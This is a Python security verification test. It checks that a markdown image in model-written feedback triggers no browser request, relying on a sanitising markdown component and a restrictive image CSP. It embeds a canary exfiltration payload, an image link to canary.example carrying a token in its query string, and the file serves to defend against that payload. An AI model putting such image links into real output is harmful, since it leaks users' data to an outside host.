"""T-09: an image in model-written feedback must not make the browser fetch anything.

Browser layer alone (plan A8): the production front end under the §10 CSP,
with feedback delivered as if written straight into the database past D's
server-side filter. The server filter (D9) and the CSP header on the real
`web` service are tested separately.
"""

from tests.support.browser_layer import browser_layer_result
from tests.verification.framework import verification


@verification(
    threat="T-09",
    control="C07",
    location=(
        "frontend/src/components/SafeMarkdown.tsx:SafeMarkdown; "
        "frontend/vite.config.ts:SECURITY_HEADERS"
    ),
    canary=(
        "Released feedback, bypassing the server filter: "
        "'![x](https://canary.example/?d=CANARY-T09-4e2f)'"
    ),
    expected=(
        "No <img> with the canary source and no request to canary.example; the image shows as "
        "'[image removed: x]'; the page carries the §10 CSP (img-src 'self' data:) with no "
        "CSP violations."
    ),
)
def test_t09_feedback_image_is_never_requested(observed, evidence):
    result = browser_layer_result("T-09")
    ev = result["evidence"]
    evidence("browser", ev)
    observed(
        f"{ev.get('canary_requests', '?')} requests to canary.example, "
        f"{ev.get('canary_imgs', '?')} canary <img>, "
        f"CSP img-src 'self' present={ev.get('csp_img_src_self', '?')}, "
        f"{ev.get('csp_violations', '?')} CSP violations; Playwright: {result['status']}"
    )
    assert result["status"] == "passed", result["errors"]
    assert ev["canary_requests"] == 0
    assert ev["canary_imgs"] == 0
    assert ev["csp_img_src_self"] is True
